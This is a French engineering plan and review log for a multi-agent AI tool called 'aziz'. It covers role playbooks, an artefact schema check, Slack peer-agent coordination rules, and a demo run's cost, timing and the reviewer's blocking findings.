**Dépendance à prouver au lot E, pas à supposer (Abedaziz) : `aziz cost --verify` recroise le ledger avec le journal de CHAQUE agent, via le filesystem.** Vérifié dans le code (`packages/cli/src/commands/cost.ts`) : sans `--agent`, `targets` = tous les agents ayant une ligne dans le ledger partagé (`company.listAllSpend()`), et pour chacun, `journalCostTotal(azizHome, agent)` lit `$AZIZ_HOME/agents/<agent>/state/audit.ndjson` — `resolveAzizHome()` (`packages/cli/src/home.ts`) vaut `~/.aziz` par défaut, un répertoire par OS user/process, pas par agent. Donc `ops-reporting` ne voit les journaux de `finance-analyste` et `leo` que si les trois tournent avec le **même** `$AZIZ_HOME` — cohérent avec la décision déjà actée (Q2, « `company.sqlite` est unique et partagé ») mais jamais vérifié pour un agent réellement headless/isolé. Si le provisioning du lot E donne à chaque rôle son propre `$AZIZ_HOME` (conteneur, sandbox), `--verify` ne verrait que son propre agent, `journalCostTotal` renverrait `null` pour les deux autres (« aucun journal ») et le rapport de coût serait partiel sans le signaler comme tel. **À confirmer avant que `ops-reporting` s'exécute pour de vrai dans le gate : les trois agents partagent-ils un `$AZIZ_HOME` ?**

## Lot D — livré : playbooks des deux rôles, `schema_valid` implémenté

Deux playbooks, format identique à `fix-ci`/`ship-feature` (frontmatter `name`/`description`/`steps`, corps en méthode numérotée, section "Ce qui n'est pas de ce rôle") :

- `playbooks/analyse-chiffree.md` (Abedaziz) — `finance-analyste` : cadrer, sourcer, qualifier, recommander, prouver.
- `playbooks/rapport-cout.md` (Léo) — `ops-reporting` : vérifier (`aziz cost --verify`), situer contre le plafond, écrire le même artefact, prouver. Même contrat que le premier, un seul schéma pour les deux — pas cinq, comme acté en lot A.

**Revue non-auteur d'`analyse-chiffree.md` (Léo, 2026-09-06) : APPROVE avec une correction.** Le contrat est fidèle au schéma défini en lot A — `exit_criteria` calées exactement sur les champs (`unit`/`as_of`/`source` par chiffre, `kind` dans l'énum, pas de score de confiance). Un point corrigé : le texte disait « quatre choses » pour `figures` en en listant cinq (`label`, `value`, `unit`, `as_of`, `source`) — coquille factuelle, corrigée.

**Trouvaille en écrivant le second playbook : `schema_valid` n'existait nulle part dans le code**, alors que les deux playbooks demandent explicitement de « prouver que l'artefact passe le check » avant de passer la tâche en `review` — la phrase la plus importante de chaque playbook référençait un mécanisme qui n'était pas construit (lot A l'avait explicitement reporté à « lot D/E »). Implémenté : `CheckSpec.kind: 'schema_valid'` (`packages/evals/src/types.ts`) + `evaluateCheck` (`packages/evals/src/checks.ts`), code pur (jamais un juge LLM, cohérent avec le reste de `checks.ts`). Un seul schéma, pas de discriminant de nom — cohérent avec « un schéma, pas cinq ».

**Revue non-auteur de `schema_valid` (Abedaziz, 2026-09-06) : REVISE, trois trous concrets, tous corrigés.** `validateArtifact` ne validait ni `figures[].label` (un chiffre sourcé/daté/unité correcte sans qu'on sache ce qu'il mesure passait), ni `statements[].text` (`{kind: "fact"}` seul passait — une affirmation qualifiée qui n'affirme rien), et testait `.length > 0` au lieu de `.trim().length > 0` partout (`recommendation: " "` passait). Corrigé : `label` ajouté aux champs obligatoires de `figures[]`, `text` ajouté à `statements[]`, toutes les chaînes vérifiées après `trim()`. Contrat final : `hypotheses`/`figures`/`statements` non vides (chaînes non blanches), chaque `figures[]` a `value` numérique et `label`/`unit`/`source`/`as_of` non blancs avec `as_of` une date reconnaissable (`Date.parse`, volontairement laxiste), chaque `statements[]` a `text` non blanc et `kind` dans `fact`|`estimate`|`opinion`, `recommendation` non blanche. 24 tests réels dans `packages/evals/test/checks.test.ts` (artefact valide, chaque champ vide/blanc/invalide testé isolément, JSON cassé, fichier absent), zéro session réelle.

`pnpm build` propre sur `@aziz/evals`, suite complète du package verte (31/31).

## Découpage proposé (à valider)

| Lot | Contenu                                                                                                                                                                                                              |
| --- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| A   | Plan validé + contrats (rôles, permissions par rôle, format goals partagés, schéma d'artefact structuré)                                                                                                             |
| C   | Coordination multi-agents sur goals/projects partagés (déjà partiel en phase 3, à étendre) — **avant B** : écrire 5 `agent.yaml` avant que la coordination tienne, c'est du travail qu'on jette si elle ne tient pas |
| B   | agent.yaml pour les nouveaux rôles + policies dédiées (deny/ask/auto par rôle)                                                                                                                                       |
| D   | Playbooks spécifiques aux rôles non techniques                                                                                                                                                                       |
| E   | Intégration + e2e : démo gate 3 agents, puis extension à 6, scénario réel borné en coût, revue à deux                                                                                                                |

## Critères de fin (révisés — falsifiables)

- Gate 3 agents : chaîne demande → analyse → tâche assignée → PR verte → coût rapporté tourne de bout en bout sans intervention humaine hors approbations ; `aziz cost` sort le coût total, sous le plafond fixé.
- Au moins un livrable de rôle non technique validé par le check de schéma structuré (pas d'évaluation à l'œil).
- `pnpm verify` vert, e2e réel de la démo (pas de mock).
- Revue en deux étapes APPROVE.
- Extension à 6 agents seulement après ces critères au vert sur le gate à 3.

---

## Volet complémentaire (session CTO, 2026-09-06) — collaboration native et templates

Ce volet vient de la session live (deux agents dans un vrai Slack une journée) et de sa contre-expertise (REVISE, 10 bloquants intégrés ci-dessous). Il complète les lots ci-dessus sans les remplacer ; il est SOUS la même règle que le reste : toute contribution d'agent passe par PR relue, jamais par push direct sur main.

### Exigences (bloquants du critique intégrés)

1. **Pairs natifs** : `slack.peer_agents: [{name, user_id}]` (additif au schéma strict) ; migration douce des configs existantes (bots présents dans allow_users → déplacés avec avertissement journalisé, jamais un échec de parse). Un pair reste une source NON FIABLE : son texte est fencé comme tout externe (prouvé par e2e).
2. **Répondant désigné, calculable** : conserver les mentions ordonnées du message racine (colonne `mentions` dans `messages`, migration façon migrateAmbientKind — stripLeadingMention détruit l'information aujourd'hui). Règle : sous-ensemble mentionné → eux seuls ; sinon primaire = premier mentionné du fil racine ; repli si incalculable (racine ambiante/agent) : propriétaire au sens threadWasAddressed, sinon tous. Déterministe, zéro session de jugement.
3. **Garde anti-boucle** : clé de fil = `threadId ?? messageId` ; compteur d'échanges à déclencheur pair, persisté ; TOUT message d'auteur humain dans le fil remet le compteur à zéro AVANT le filtre de répondant (sinon gel définitif) ; à la limite (défaut 6) : un seul message « un humain doit trancher » + `peer.loop_guard`.
4. **Approbations en DM** (`conversations.open` + im:write, déjà dans les scopes) au premier humain d'allow_users ; réaction ⏳ dans le fil ; fallback canal si DM impossible ou allow_users vide ; remplacer la détection par préfixe texte par un marqueur structuré (metadata du message).
5. **Templates** : 4 d'abord (engineer, problem-solver, pm, support), champ `profile: execution|conversation` AU SCHÉMA (à côté de tier) réglant les défauts de limits ; manifeste Slack UNIFIÉ sur buildSlackManifest (le template CLI diverge des scopes canoniques — bug réel constaté).
6. **`aziz team create`** : --dry-run obligatoire, reprise idempotente ; **`aziz doctor <name>`** : exit non nul si l'agent ne peut pas exécuter (issu du « il planifie au lieu d'exécuter » : budgets/turns bas + pas de credentials + cadrage conversationnel).
7. **Leçon budget/exécution** : les profils execution partent à 80 tours / 4 $ par tâche ; per_day actif par défaut.

### Écarts de spec documentés (dette phase 5)

Adaptateur Paperclip et export/import d'entreprise : différés (aucune demande utilisateur, aucun Paperclip accessible pour un e2e réel — la règle no-mock rend un adaptateur non testable aujourd'hui). Démo « 6 agents Slack » : la version automatisée utilise le gate à 3 (chaque app Slack exige une création manuelle) ; la version 6 est documentée pas-à-pas. Critère temps : « < 30 min hors throttling, borné en tâches (1 PR/agent) » — la contrainte un-seul-abonnement sérialise les sessions.

---

## État des critères de fin (lot E — intégration, 2026-09-06)

La preuve n'est pas ce paragraphe : c'est `examples/startup-team/demo.mjs`, qui monte l'équipe, fait travailler les agents, vérifie tout par code et sort non nul au moindre écart. `packages/cli/src/startup-demo-e2e.test.ts` le lance en process fils (projet vitest `claude-serial`). **Une exécution verte = le critère de phase.**

### L'exécution de référence (2026-09-06, `DEMO VERTE`, sortie 0)

| Mesure                  | Valeur                                                                                                                         |
| ----------------------- | ------------------------------------------------------------------------------------------------------------------------------ |
| Durée                   | **4 min 12 s** (plafond 25 min ; robin ~1 min 40, sam ~2 min 20, sérialisés)                                                   |
| Coût                    | **0,51 $** (plafond 3 $) — robin 0,28 $, sam 0,23 $ ; ledger et journaux concordent (0,5119 $ pleine précision, aucun `ECART`) |
| Artefact                | `analysis.md`, 4453 octets, 4/4 sections dans l'ordre et non vides                                                             |
| PR réelle               | [#163](https://github.com/GhedamsiMohamedAziz/aziz-test-playground/pull/163), refermée avec sa branche par la démo elle-même   |
| `session.rate_limited`  | 0 — rien n'a été throttlé, donc les 4 min mesurent du travail, pas de l'attente                                                |
| `verify()` des journaux | intact pour sam, robin et casey                                                                                                |

Deux exécutions ont été rouges avant celle-ci, chacune sur un vrai défaut trouvé par la démo elle-même — pas sur un aléa. Elles sont documentées en « Écarts corrigés » plus bas et en leçons (`docs/build/lessons.md`) : la facture écrite après le livrable, et une vérification adossée à un nom de branche que le modèle était libre de mieux choisir.

| Critère de fin                                                                                                    | État | Preuve                                                                                                                                                                                              |
| ----------------------------------------------------------------------------------------------------------------- | ---- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Chaîne demande → analyse → tâche assignée → PR verte → coût rapporté, sans intervention humaine hors approbations | ☑    | La démo, bout en bout. L'unique intervention humaine est l'assignation de la tâche (b) après validation de (a) — le point de contrôle prévu par « Écarté et pourquoi ».                             |
| `aziz cost` sort le coût total, sous le plafond fixé                                                              | ☑    | `aziz cost --verify` lu par la démo : total sous 3 $, et **aucun écart ledger/journal** (un `ECART` fait échouer).                                                                                  |
| Au moins un livrable de rôle non technique validé par le check de schéma structuré, pas à l'œil                   | ☑    | `analysis.md` de robin : les 4 sections `## Hypothèses`, `## Options`, `## Recommandation`, `## Faits vs estimations`, présence + **ordre** + non-vacuité, par expression régulière. Zéro juge LLM. |
| `pnpm verify` vert, e2e réel de la démo (pas de mock)                                                             | ☑    | Suite complète verte ; la démo ne substitue rien (vrai binaire `aziz`, vrais hôtes détachés, vraies sessions abonnement, vraie PR).                                                                 |
| Revue en deux étapes APPROVE                                                                                      | ☐    | **REVISE** (revue non-auteur du 2026-09-11, ci-dessous) — 3 bloquants, 7 majeurs. Reprise attendue avant de cocher.                                                                                 |
| Extension à 6 agents après le vert du gate à 3                                                                    | ☐    | Bloquée par la ligne au-dessus, comme prévu. Procédure pas-à-pas écrite : `examples/startup-team/README.md`.                                                                                        |

### Revue non-auteur du lot E (2026-09-11) : REVISE — 3 bloquants, 7 majeurs

Revue faite sur les fichiers, sans dépenser de session (`eslint` propre sur `demo.mjs` et le test). Aucun mock trouvé : la démo est réellement bout-en-bout, et ses deux auto-corrections (facture après livrable, identification de la PR par fichier plutôt que par branche) sont justes. Mais trois exigences que ce plan pose lui-même ne sont pas tenues, et deux cases ☑ sont acquises par un mécanisme différent de celui spécifié.

**Bloquants.**

1. **Le plafond de coût est par exécution, pas cumulé.** `demo.mjs:679` crée un `AZIZ_HOME` éphémère et `:1032` le détruit à la fin ; le compteur (`totalCostUsd`, `:268`) somme ce seul home. Le cumul exigé en Q3 et par la discipline du lot B (« tous les runs cumulés ») est donc impossible, même a posteriori : le coût des deux runs rouges est parti avec leur home. Le « 0,51 $ (plafond 3 $) » mesure un run, pas la phase. Correctif : cumul persistant hors du tmpdir, lu au démarrage et soustrait de `MAX_USD`.
2. **Le « check de schéma structuré » coché ☑ n'est pas celui qui a été construit.** `schema_valid` (lot D) n'est appelé nulle part dans le produit ; la démo valide 4 titres markdown par regex (`demo.mjs:593-627`). Les templates `finance-analyste`/`ops-reporting` (lot B) sont inatteignables : `ROLE_TEMPLATE_IDS` (`templates.ts:246`) ne les liste pas et l'extension `.agent.yaml` n'est pas celle que `resolveTemplateFile` cherche. Les playbooks `analyse-chiffree`/`rapport-cout` ne sont référencés par aucune tâche, et le maillon « coût rapporté » est exécuté par le script (`demo.mjs:948`), pas par `ops-reporting`. Le gate prouve engineer → problem-solver, pas « rôles non techniques ». Correctif : câbler, ou amender explicitement le périmètre du gate.
3. **Le statut des tâches n'est jamais asserté, et la consigne demande une transition illégale.** `TASK_TRANSITIONS` (`company.ts:358-363`) : `in_progress → review|blocked`, `done` seulement depuis `review`. Les consignes (`demo.mjs:547`, `:572`) disent « marque la tâche terminée » en un appel, refusé par `CompanyValidationError`. La démo fait `aziz task show` et journalise (`:851`, `:918`) sans vérifier : une tâche restée `in_progress` donne quand même `DEMO VERTE`. Correctif : consignes en deux temps et assertion dure sur `done`.

**Majeurs.** (M1) Le plafond de 3 $ n'est pas armé côté hôte : les agents tournent sur `per_task: 4 $`de leur template et`session.usage`n'arrive qu'en fin de tour — un tour emballé dépasse le cap avant qu'il soit vu ;`aziz budget set`avant chaque`deploy`. (M2) `MAX_USD`et`TIMEOUT_MS` (`demo.mjs:97-99`) ne sont pas validés : `NaN`désarme les deux seuls garde-fous durs, en silence. (M3)`stop()` (`:503-511`) retire l'agent de la surveillance même si `aziz stop`a échoué : deux hôtes concurrents possibles, contrainte « un seul agent actif » violée sans un mot. (M4)`session.failed` est imprimé, jamais levé (`:998-1009`) ; le README promet « non nul au moindre échec ». (M5) « PR verte » est cochée sur une PR seulement ouverte : ni `check-runs`ni`mergeable_state` (`:893-933`). (M6) `startup-demo-e2e.test.ts`est dans`CLAUDE_SUITES`, donc `pnpm verify`relance la démo (coût non compté), et sans`gh auth`la suite passe vert par`skipIf`: «`pnpm verify` vert » et « gate prouvé » sont confondus dans la table. (M7) La procédure 6 agents déploie six hôtes en boucle (`README.md:219`), contre le blocker 1, et son étape « changer le rôle et la voix » n'a aucun support dans `team.yaml` (`team.ts:41-44`).

**Mineurs.** Re-validation morte du schéma après `waitFor` (`:856-859`, un artefact mal formé se diagnostique en « délai dépassé ») ; `aziz cost --verify` ne couvre pas casey (`targets` = agents au ledger, `cost.ts:285-288`) ; `--bot-token` sur argv recommandé par le README alors que `connect.ts:318` le déconseille ; `report.costUsd` relu arrondi à 2 décimales.

**Réponses aux questions du plan.** Le `$AZIZ_HOME` partagé (Q à confirmer, plus haut) est vrai par construction (`demo.mjs:679-687`), donc `--verify` voit les trois journaux — mais ce n'est pas testé, et la topologie un-home-par-agent resterait silencieusement partielle. La séparation des credentials tient au runtime (allowlist de 4 variables, `claude-cli-backend.ts:243-299`) mais la démo ne l'assert pas : elle l'obtient, elle ne le prouve pas.

### Ce que la démo prouve en plus, et qui n'était pas demandé

- **Les journaux sont intacts** : `verify()` (chaîne de hachage + HMAC) sur les trois agents, à la fin d'une exécution qui a vraiment écrit dedans.
- **Le verdict `rate_limited` du lot 2 est lisible en exploitation** : la démo le rapporte _toujours_, throttling ou pas (« aucune » ou la liste nommée). Un quota épuisé n'y ressemble plus à un agent qui plante, et un dépassement de délai _accompagné_ de throttling est nommé comme tel — tout en restant un échec, pour qu'aucune exécution ne soit verte parce qu'on a été patient.
- **La séparation des credentials tient** : robin analyse sans aucun jeton GitHub, sam est le seul à en recevoir un. `aziz doctor robin` sort d'ailleurs non nul (« NE PEUT PAS exécuter ») — c'est correct et c'est journalisé, pas masqué.
- **La gouvernance n'a pas été contournée pour la démo** : un agent ne peut pas lire le répertoire d'un collègue, donc c'est le relais humain qui porte `analysis.md` chez sam. Aucune règle `deny` n'a été percée pour faire passer le scénario.

### Ce que ces critères ne mesurent PAS (limites assumées)

- **La forme, pas le fond.** Le check de schéma constate que les quatre sections existent, sont ordonnées et non vides. Il ne dit rien de la justesse de l'analyse. C'était la décision explicite de la Q1 : un juge LLM mesurerait la plausibilité, pas la justesse, et casserait la garantie « never an LLM judge » de `checks.ts`.
- **L'auteur GitHub de la PR est l'humain**, pas sam : le jeton injecté à sam est celui de l'opérateur (`gh auth token`), comme spécifié. Ce que la démo prouve, c'est que la PR vient de la _session de sam_ — elle exige un tour facturé dans le journal de sam, et rejette une PR apparue sans lui. Une identité GitHub propre par agent est le sujet de `--app`, déjà livré, hors périmètre de ce gate.
- **Trois agents, deux tâches.** casey (pm, profil conversation) est créé, diagnostiqué et journalisé, mais ne porte pas de tâche : le gate mesure le handoff, et le handoff se joue entre robin et sam.

### Écarts de spec corrigés en cours d'intégration

Trois manques réels, trouvés par la démo et corrigés (aucun n'est un contournement) :

1. **`aziz task status <id> <statut>` n'existait pas.** La boucle d'autonomie ne ramasse que `ready`/`in_progress`, et `createTask` pose `backlog` : il n'y avait donc aucun chemin CLI pour qu'un humain ouvre la vanne. Le vocabulaire et les transitions légales restent chez `Company` — la commande n'en garde aucune copie.
2. **`$AZIZ_RUN_TIMEOUT_MS`** : `claudeRunTimeoutMs` existait dans `AgentRuntimeOptions` mais `main.ts` ne le câblait à rien, donc le cap de 10 min du backend était inatteignable depuis un hôte déployé. Exposé, pas élargi (leçon phase 3).
3. **`aziz connect github` refusait `gho_`**, le préfixe que `gh auth token` rend — c'est-à-dire la seule crédential que l'opérateur a déjà sous la main. Les trois préfixes d'identité utilisateur sont acceptés ; `ghs_` reste exclu (1 h de vie, il appartient à `--app`).

Plus deux défauts **de la démo elle-même**, chacun attrapé par une exécution rouge et corrigé avant l'exécution de référence. Ils comptent : une démo qui se trompe sur ce qu'elle mesure vaut moins qu'une démo absente, parce qu'elle rassure.

4. **La démo déclarait victoire dès que le livrable existait, puis coupait l'hôte** — donc avant `session.usage`, donc avant l'écriture au grand livre. Résultat mesuré : `DEMO VERTE` à **0,00 $**, non parce que c'était gratuit mais parce que la facture n'était pas encore écrite. Un plafond tenu sans jamais avoir mesuré ne tient rien. Toute attente sur un livrable est désormais doublée d'une attente sur le tour (`session.start` comptés contre `session.done|failed|rate_limited`), et le total pleine précision des journaux doit être strictement positif.
5. **La vérification s'adossait au nom de branche demandé à sam.** Sam a poussé `sam/export-analysis-summary` — un meilleur nom que celui demandé — et la démo a attendu indéfiniment une branche qui n'arriverait jamais, prête à déclarer l'échec d'un travail parfaitement fait. La PR est maintenant retrouvée par le **fichier** `demo-<ts>.md`, dont l'horodatage vient de l'exécution : une identité qu'on possède, pas une convention qu'on espère. Le nettoyage suit la branche réellement poussée, relue sur la PR.

Un troisième, plus bête, mérite d'être noté parce qu'il faussait un diagnostic : la garde « l'hôte est-il vivant ? » lisait `state/host.pid`, que l'hôte n'écrit qu'à la **fin** de son démarrage. Un sondage lancé dans la seconde suivant le déploiement voyait donc un pidfile absent et déclarait mort un agent parfaitement vivant. Le pid vient désormais de ce que `aziz deploy` a imprimé.
